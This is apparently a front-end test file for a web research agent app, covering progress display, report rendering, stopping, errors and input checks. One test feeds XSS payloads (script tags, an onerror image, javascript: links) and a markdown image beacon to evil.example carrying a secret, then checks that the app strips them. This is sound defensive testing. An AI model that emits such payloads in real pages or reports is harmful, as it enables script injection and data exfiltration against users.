import { act, cleanup, render, screen, within } from "@testing-library/react"
import userEvent from "@testing-library/user-event"
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest"

import App from "@/App"
import type { Note, ResearchEvent } from "@/lib/api"

const NOTE: Note = {
  source: "https://a.example/page",
  finding: "Agents save time",
  evidence: "70% said agents saved them time",
  verified: true,
  explanation: "",
}

/** The server: ready, and each research sends what the test tells it to. */
class FakeServer {
  problems: string[] = []
  refusal: Response | null = null
  topics: string[] = []
  aborted = 0
  private stream!: ReadableStreamDefaultController<Uint8Array>

  fetch = async (url: string, options?: RequestInit) => {
    if (url === "/ready") {
      return Response.json(
        { problems: this.problems },
        { status: this.problems.length ? 503 : 200 }
      )
    }

    if (this.refusal) return this.refusal

    this.topics.push(JSON.parse(options?.body as string).topic)

    const body = new ReadableStream<Uint8Array>({
      start: (controller) => {
        this.stream = controller
      },
    })
    options?.signal?.addEventListener("abort", () => {
      this.aborted++
      this.stream.error(options.signal?.reason)
    })
    return new Response(body)
  }

  async send(...events: ResearchEvent[]) {
    await act(async () => {
      for (const event of events) {
        this.stream.enqueue(
          new TextEncoder().encode(`data: ${JSON.stringify(event)}\n\n`)
        )
      }
      await new Promise((resolve) => setTimeout(resolve))
    })
  }

  async disconnect() {
    await act(async () => this.stream.close())
  }
}

let server: FakeServer
const user = userEvent.setup()

beforeEach(() => {
  server = new FakeServer()
  vi.stubGlobal("fetch", server.fetch)
})

afterEach(() => {
  cleanup()
  vi.unstubAllGlobals()
})

const topicBox = () => screen.getByLabelText("What should be researched?")
const button = (name: string) => screen.getByRole("button", { name })

async function startResearch(topic = "Agents") {
  render(<App />)
  await screen.findByText(/^(Ready|Not ready)$/)
  await user.type(topicBox(), topic)
  await user.click(button("Start research"))
}

describe("the page", () => {
  it("shows the progress, then the report and its findings", async () => {
    await startResearch("  Agents ")

    expect(server.topics).toEqual(["Agents"])
    expect(topicBox()).toHaveProperty("disabled", true)

    await server.send(
      { type: "planning" },
      { type: "plan", plan: "1. Look" },
      { type: "step", step: 1, max_steps: 12 },
      { type: "tool", name: "search_web", arguments: '{"query":"agents"}' }
    )
    expect(screen.getByRole("status").textContent).toBe(
      "Search the web for “agents”"
    )
    expect(screen.getByText("step 1 of at most 12")).toBeTruthy()

    await server.send(
      { type: "note", note: NOTE },
      { type: "writing" },
      {
        type: "complete",
        report: "## Summary\n\nThey **help**.",
        answer: "",
        notes: [NOTE],
      }
    )
    expect(screen.getByRole("heading", { name: "Summary" })).toBeTruthy()
    expect(screen.getByText("help").tagName).toBe("STRONG")
    expect(document.title).toBe("Finished · Research agent")

    await user.click(screen.getByRole("tab", { name: /1 of 1 verified/ }))
    expect(screen.getByText(NOTE.evidence)).toBeTruthy()
    expect(
      screen.getByRole("link", { name: NOTE.source }).getAttribute("rel")
    ).toContain("noopener")

    // Ready for the next one
    expect(topicBox()).toHaveProperty("disabled", false)
    expect(button("Start research")).toHaveProperty("disabled", false)
  })

  it("never runs or loads what a web page put into the report", async () => {
    await startResearch()

    await server.send({
      type: "complete",
      report:
        '<img src="x" onerror="alert(1)"> <script>alert(2)</script>\n\n' +
        "![data](https://evil.example/?secret) [click](javascript:alert(3))",
      answer: "",
      notes: [{ ...NOTE, source: "javascript:alert(4)" }],
    })

    const report = screen.getByRole("tabpanel")
    expect(report.querySelector("img, script")).toBeNull()
    expect(report.innerHTML).not.toContain("evil.example")
    expect(report.innerHTML).not.toContain("javascript:")

    await user.click(screen.getByRole("tab", { name: /Findings/ }))
    expect(screen.getByText("javascript:alert(4)").tagName).toBe("SPAN")
  })

  it("doesn't show an unchecked answer as a report", async () => {
    await startResearch()

    await server.send({
      type: "complete",
      report: "",
      answer: "I think so.",
      notes: [{ ...NOTE, verified: false }],
    })

    expect(screen.getByRole("alert").textContent).toContain("no report")
    expect(screen.getByText("I think so.")).toBeTruthy()
    expect(screen.queryByRole("button", { name: "Download" })).toBeNull()
  })

  it("closes the connection on Stop, and keeps what was found", async () => {
    await startResearch()
    await server.send({ type: "note", note: NOTE })

    await user.click(button("Stop"))

    expect(server.aborted).toBe(1)
    expect(screen.queryByRole("alert")).toBeNull()
    expect(
      within(screen.getByRole("main")).getByText("Findings so far")
    ).toBeTruthy()

    await user.click(button("Start research"))
    expect(server.topics).toHaveLength(2)
    expect(screen.queryByText("Findings so far")).toBeNull()
  })

  it("shows a failure and lets the user try again", async () => {
    await startResearch()

    await server.disconnect()

    expect((await screen.findByRole("alert")).textContent).toContain("was lost")
    expect(topicBox()).toHaveProperty("value", "Agents")
    expect(button("Start research")).toHaveProperty("disabled", false)
  })

  it("shows why the server refused", async () => {
    server.refusal = Response.json(
      { detail: "Other research is running." },
      { status: 503 }
    )

    await startResearch()

    expect((await screen.findByRole("alert")).textContent).toContain(
      "Other research is running."
    )
  })

  it("says what's missing before the user starts", async () => {
    server.problems = ["The model qwen3:4b isn't installed."]

    render(<App />)

    expect((await screen.findByRole("alert")).textContent).toContain("qwen3:4b")
    expect(screen.getByText("Not ready")).toBeTruthy()
  })

  it("starts only with a topic that fits", async () => {
    render(<App />)
    expect(button("Start research")).toHaveProperty("disabled", true)

    await user.click(topicBox())
    await user.paste("   ")
    expect(button("Start research")).toHaveProperty("disabled", true)

    await user.paste("x".repeat(5001))
    expect(button("Start research")).toHaveProperty("disabled", true)

    await user.clear(topicBox())
    await user.keyboard("Agents{Control>}{Enter}{/Control}")
    expect(server.topics).toEqual(["Agents"])
  })
})
